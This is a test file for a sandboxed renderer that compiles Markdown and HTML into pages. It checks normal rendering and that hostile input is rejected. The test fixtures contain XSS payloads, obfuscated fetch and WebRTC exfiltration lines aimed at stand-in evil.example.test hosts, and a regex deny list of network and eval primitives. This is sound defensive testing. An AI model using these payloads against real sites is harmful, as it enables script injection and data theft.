import { describe, expect, test } from "bun:test";

import { ArtifactPreferences } from "../../wire/artifact-wire";
import {
  ArtifactRejectedError,
  evaluateInteractiveExpression,
  REVIEWED_INTERACTIVE_RUNTIME_CSP_HASH,
  REVIEWED_INTERACTIVE_RUNTIME_JS,
} from "./artifact-interactive";
import {
  artifactResponseHeadersOf,
  compileArtifactDraft,
  offlineLifeTokensCss,
} from "./artifact-render";

const DEFAULT_PREFS = ArtifactPreferences.parse({});

// 1x1 transparent PNG (synthetic test fixture).
const TINY_PNG_BASE64 =
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";

describe("artifact-render: offline styling and synthetic consumers", () => {
  test("offlineLifeTokensCss strips remote font imports while preserving Life light/dark tokens", () => {
    const css = offlineLifeTokensCss();
    expect(css).toContain("--bg:");
    expect(css).toContain("--fg:");
    expect(css).toContain("light-dark(");
    expect(css).not.toMatch(/@import/iu);
    expect(css).not.toMatch(/fonts\.googleapis\.com/iu);
  });

  test("compiles a synthetic Markdown trip guide with tables, tasks, inline SVG, local asset, diagram fallback and zero JS", () => {
    const source = [
      "# Kyoto 3-Day Guide",
      "",
      "- [x] Book Shinkansen",
      "- [ ] Reserve tea house",
      "",
      "| Day | Area | Budget |",
      "| --- | --- | --- |",
      "| 1 | Higashiyama | 8,500 JPY |",
      "| 2 | Arashiyama | 6,200 JPY |",
      "",
      "![Map pin](assets/pin.png)",
      "",
      '<svg viewBox="0 0 100 20" width="100" height="20"><rect x="0" y="0" width="80" height="20" fill="currentColor" /></svg>',
      "",
      "```mermaid",
      "graph LR",
      "  Station --> Temple",
      "```",
    ].join("\n");

    const compiled = compileArtifactDraft(
      {
        assets: [
          {
            dataBase64: TINY_PNG_BASE64,
            mime: "image/png",
            path: "assets/pin.png",
          },
        ],
        format: "markdown",
        source,
        title: "Kyoto 3-Day Guide",
      },
      DEFAULT_PREFS
    );

    // Markdown runs with zero scripts in both outer wrapper and inner opaque sandbox.
    expect(compiled.wrapperHtml).toContain('sandbox=""');
    expect(compiled.wrapperHtml).toContain("Hosted by me with Life");
    expect(compiled.wrapperHtml).toContain('id="life-t-light"');
    expect(compiled.wrapperHtml).toContain('id="life-t-dark"');
    expect(compiled.wrapperHtml).toContain("prefers-reduced-motion");
    expect(compiled.wrapperHtml).not.toContain("<script");
    expect(compiled.wrapperHtml).not.toContain("fonts.googleapis.com");

    expect(compiled.documentHtml).toContain("script-src &#39;none&#39;");
    expect(compiled.documentHtml).toContain("<table>");
    expect(compiled.documentHtml).toContain('type="checkbox"');
    expect(compiled.documentHtml).toContain("disabled");
    expect(compiled.documentHtml).toContain("data:image/png;base64,");
    expect(compiled.documentHtml).toContain("<svg");
    expect(compiled.documentHtml).toContain("life-diagram-fallback");
    expect(compiled.documentHtml).toContain("Station --&gt; Temple");
    expect(compiled.warnings.some((w) => w.includes("Diagram block"))).toBe(
      true
    );

    const headers = artifactResponseHeadersOf(compiled.manifestDigest);
    expect(headers["cache-control"]).toBe("no-store");
    expect(headers["referrer-policy"]).toBe("no-referrer");
    expect(headers["x-robots-tag"]).toContain("noindex");
    expect(headers["x-frame-options"]).toBe("DENY");
    expect(headers["content-security-policy"]).toContain("script-src 'none'");
    expect(headers["x-life-artifact-digest"]).toBe(compiled.manifestDigest);
  });

  test("respects disabled useLifeTheme, themeSwitch and footer in BOTH inner document and outer wrapper", () => {
    const custom = compileArtifactDraft(
      {
        format: "markdown",
        source: "# Note\n\nPlain content.",
        style: {
          footer: "Prepared for the weekend trip",
          themeSwitch: false,
          useLifeTheme: false,
        },
        title: "Custom Note",
      },
      DEFAULT_PREFS
    );
    expect(custom.wrapperHtml).toContain("Prepared for the weekend trip");
    expect(custom.wrapperHtml).not.toContain("Hosted by me with Life");
    expect(custom.wrapperHtml).not.toContain('id="life-t-dark"');
    expect(custom.documentHtml).not.toContain("--face-rose");
    // Disabling useLifeTheme must not silently inject Life's palette tokens into the wrapper either.
    expect(custom.wrapperHtml).not.toContain("--face-rose");
    expect(custom.wrapperHtml).toContain("--bg: Canvas;");

    const noFooter = compileArtifactDraft(
      {
        format: "markdown",
        source: "# Clean\n\nNo footer.",
        style: { footer: null },
        title: "Clean",
      },
      DEFAULT_PREFS
    );
    expect(noFooter.wrapperHtml).not.toContain("life-footer");
    expect(noFooter.wrapperHtml).not.toContain("Hosted by me with Life");
  });

  test("compiles a declarative interactive Trip Split Calculator with hash-pinned reviewed runtime and zero unsafe-inline scripts", () => {
    const html = [
      "<main>",
      "<h1>Trip Split Calculator</h1>",
      '<label>Total <input id="total" name="total" type="number" min="0" value="120"></label>',
      '<label>Tip % <input id="tip" name="tip" type="number" min="0" max="100" value="10"></label>',
      '<label>People <input id="people" name="people" type="number" min="1" value="4"></label>',
      '<button type="button" data-set="tip=15">15% tip</button>',
      '<button type="button" data-step="people:+1">+1 person</button>',
      '<button type="button" data-reset>Reset</button>',
      '<output id="out" data-calc="people > 0 && total >= 0 ? (total * (1 + tip / 100)) / people : 0/0" data-decimals="2" data-prefix="$" data-fallback="Enter valid numbers">$33.00</output>',
      '<p data-show="people <= 0 || total < 0">Enter positive values.</p>',
      "</main>",
    ].join("\n");

    const compiled = compileArtifactDraft(
      {
        format: "html",
        source: html,
        title: "Trip Split Calculator",
      },
      DEFAULT_PREFS
    );

    expect(compiled.wrapperHtml).toContain('sandbox="allow-scripts"');
    expect(compiled.wrapperHtml).not.toContain("allow-same-origin");
    expect(compiled.wrapperHtml).not.toContain("allow-forms");
    expect(compiled.wrapperHtml).not.toContain("allow-popups");
    expect(compiled.wrapperHtml).not.toContain("allow-top-navigation");
    expect(compiled.documentHtml).toContain("connect-src &#39;none&#39;");
    expect(compiled.documentHtml).toContain(
      `script-src &#39;sha256-${REVIEWED_INTERACTIVE_RUNTIME_CSP_HASH}&#39;`
    );
    expect(compiled.documentHtml).not.toContain("unsafe-inline&#39;; connect");
    expect(compiled.documentHtml).toContain("Trip Split Calculator");

    // Verify reviewed runtime itself contains zero network, WebRTC, eval or DOM-injection primitives.
    expect(REVIEWED_INTERACTIVE_RUNTIME_JS).not.toMatch(
      /\b(?:fetch|XMLHttpRequest|WebSocket|RTCPeerConnection|EventSource|sendBeacon|Worker|eval|Function|innerHTML|outerHTML|insertAdjacentHTML|document\.write)\b/u
    );

    // Verify calculator math and broken-input fallback via the pure expression evaluator.
    const expr =
      "people > 0 && total >= 0 ? (total * (1 + tip / 100)) / people : 0/0";
    expect(
      evaluateInteractiveExpression(expr, { people: 4, tip: 10, total: 120 })
    ).toBeCloseTo(33, 6);
    expect(
      evaluateInteractiveExpression(expr, { people: 4, tip: 15, total: 120 })
    ).toBeCloseTo(34.5, 6);
    expect(
      Number.isNaN(
        evaluateInteractiveExpression(expr, { people: 0, tip: 10, total: 120 })
      )
    ).toBe(true);
    expect(
      evaluateInteractiveExpression("round(clamp(x, 0, 100) / 3, 2)", {
        x: 150,
      })
    ).toBe(33.33);
  });

  test("static standalone HTML with no declarative interactive attributes runs with sandbox=\"\" and script-src 'none'", () => {
    const compiled = compileArtifactDraft(
      {
        format: "html",
        source: "<main><h1>Static Layout</h1><p>Custom CSS only.</p></main>",
        title: "Static Layout",
      },
      DEFAULT_PREFS
    );
    expect(compiled.wrapperHtml).toContain('sandbox=""');
    expect(compiled.documentHtml).toContain("script-src &#39;none&#39;");
    expect(compiled.documentHtml).not.toContain("<script");
  });
});

describe("artifact-render: hostile and denied input classes", () => {
  test("Markdown sanitizer strips hostile HTML, SVG script/foreignObject/use, unsafe URLs and remote images while keeping readable fallback", () => {
    const hostileMarkdown = [
      "# Trip Notes",
      "",
      "Safe paragraph text.",
      "",
      "<script>alert(1)</script>",
      "",
      '<img src="https://tracker.example.test/pixel.png" onerror="alert(1)">',
      "",
      '<svg onload="alert(1)" viewBox="0 0 10 10"><script>evil()</script><foreignObject><div>injected</div></foreignObject><use href="https://evil.example.test/a.svg#x"/><circle cx="5" cy="5" r="4"/></svg>',
      "",
      "[click](javascript:alert(1)) [obf](java\tscript:alert(1)) [vb](vbscript:msgbox(1)) [ok](https://example.com/guide)",
      "",
      '<iframe src="https://evil.example.test"></iframe>',
      "",
      '<form action="https://evil.example.test"><input type="text" name="secret"></form>',
      "",
      '<style>@import url("https://evil.example.test/x.css");</style>',
    ].join("\n");

    const compiled = compileArtifactDraft(
      {
        format: "markdown",
        source: hostileMarkdown,
        title: "Sanitized Notes",
      },
      DEFAULT_PREFS
    );

    expect(compiled.documentHtml).toContain("Safe paragraph text.");
    expect(compiled.documentHtml).not.toContain("<script");
    expect(compiled.documentHtml).not.toContain("onerror");
    expect(compiled.documentHtml).not.toContain("onload");
    expect(compiled.documentHtml).not.toContain("foreignObject");
    expect(compiled.documentHtml).not.toContain("<use");
    expect(compiled.documentHtml).not.toContain(["java", "script:"].join(""));
    expect(compiled.documentHtml).not.toContain("vbscript:");
    expect(compiled.documentHtml).not.toContain("tracker.example.test");
    expect(compiled.documentHtml).not.toContain("<iframe");
    expect(compiled.documentHtml).not.toContain("<form");
    expect(compiled.documentHtml).not.toContain(
      'href="https://evil.example.test'
    );
    expect(compiled.documentHtml).toContain('href="https://example.com/guide"');
    expect(compiled.documentHtml).toContain('referrerpolicy="no-referrer"');
    expect(compiled.documentHtml).toContain("<circle");
    expect(compiled.warnings.length).toBeGreaterThan(0);
  });

  test.each([
    [
      "remote script src",
      '<script src="https://cdn.example.test/app.js"></script>',
      "forbidden_script",
    ],
    [
      "inline script (any arbitrary JS)",
      "<script>console.log(1);</script>",
      "forbidden_script",
    ],
    [
      "WebRTC exfiltration script",
      "<script>new RTCPeerConnection({iceServers:[{urls:'stun:evil.example.test'}]});</script>",
      "forbidden_script",
    ],
    [
      "obfuscated fetch script",
      "<script>window['fe'+'tch']('https://evil.example.test');</script>",
      "forbidden_script",
    ],
    [
      "module script",
      '<script type="module">import x from "./a.js";</script>',
      "forbidden_script",
    ],
    [
      "inline event handler",
      '<button onclick="alert(1)">Go</button>',
      "forbidden_event_handler",
    ],
    [
      "disallowed function in data-calc",
      '<output data-calc="fetch(1)"></output>',
      "invalid_interactive_expr",
    ],
    [
      "disallowed eval in data-calc",
      '<output data-calc="eval(1)"></output>',
      "invalid_interactive_expr",
    ],
    [
      "property access in data-calc",
      '<output data-calc="window.location"></output>',
      "invalid_interactive_expr",
    ],
    [
      "malformed data-step",
      '<button type="button" data-step="people:alert(1)">+</button>',
      "invalid_interactive_expr",
    ],
    [
      "iframe element",
      '<iframe src="about:blank"></iframe>',
      "forbidden_element",
    ],
    [
      "form element",
      '<form action="/submit"><button>Send</button></form>',
      "forbidden_element",
    ],
    [
      "meta redirect",
      '<meta http-equiv="refresh" content="0;url=https://evil.example.test">',
      "forbidden_element",
    ],
    [
      "external link stylesheet",
      '<link rel="stylesheet" href="https://evil.example.test/a.css">',
      "forbidden_element",
    ],
    [
      "base element",
      '<base href="https://evil.example.test/">',
      "forbidden_element",
    ],
    [
      "download attribute",
      '<a href="#x" download="a.txt">dl</a>',
      "forbidden_attribute",
    ],
    [
      "popup target",
      '<a href="https://example.com" target="_blank">open</a>',
      "forbidden_popup_target",
    ],
    [
      "CSS @import",
      "<style>@import url('https://evil.example.test/a.css');</style>",
      "unsafe_css",
    ],
    [
      "CSS remote url()",
      "<style>body{background:url(https://evil.example.test/bg.png)}</style>",
      "unsafe_css",
    ],
    [
      "remote img src",
      '<img src="https://evil.example.test/x.png">',
      "unapproved_image_src",
    ],
    [
      "disk traversal img src",
      '<img src="../secret.png">',
      "unapproved_image_src",
    ],
    ["javascript link", '<a href="java\tscript:alert(1)">x</a>', "unsafe_url"],
  ])("standalone HTML fails closed on %s", (_label, source, expectedCode) => {
    let caught: unknown;
    try {
      compileArtifactDraft(
        { format: "html", source, title: "Hostile" },
        DEFAULT_PREFS
      );
    } catch (error) {
      caught = error;
    }
    expect(caught).toBeInstanceOf(ArtifactRejectedError);
    expect(
      caught instanceof ArtifactRejectedError ? caught.code : undefined
    ).toBe(expectedCode);
  });

  test("rejects SVG asset that reduces to no safe root and rejects oversized sources", () => {
    expect(() =>
      compileArtifactDraft(
        {
          assets: [
            {
              dataBase64: Buffer.from("<script>alert(1)</script>").toString(
                "base64"
              ),
              mime: "image/svg+xml",
              path: "assets/bad.svg",
            },
          ],
          format: "markdown",
          source: "![x](assets/bad.svg)",
          title: "Bad SVG",
        },
        DEFAULT_PREFS
      )
    ).toThrow(ArtifactRejectedError);

    expect(() =>
      compileArtifactDraft(
        {
          format: "markdown",
          source: "a".repeat(512 * 1024 + 1),
          title: "Too Big",
        },
        DEFAULT_PREFS
      )
    ).toThrow(ArtifactRejectedError);
  });
});
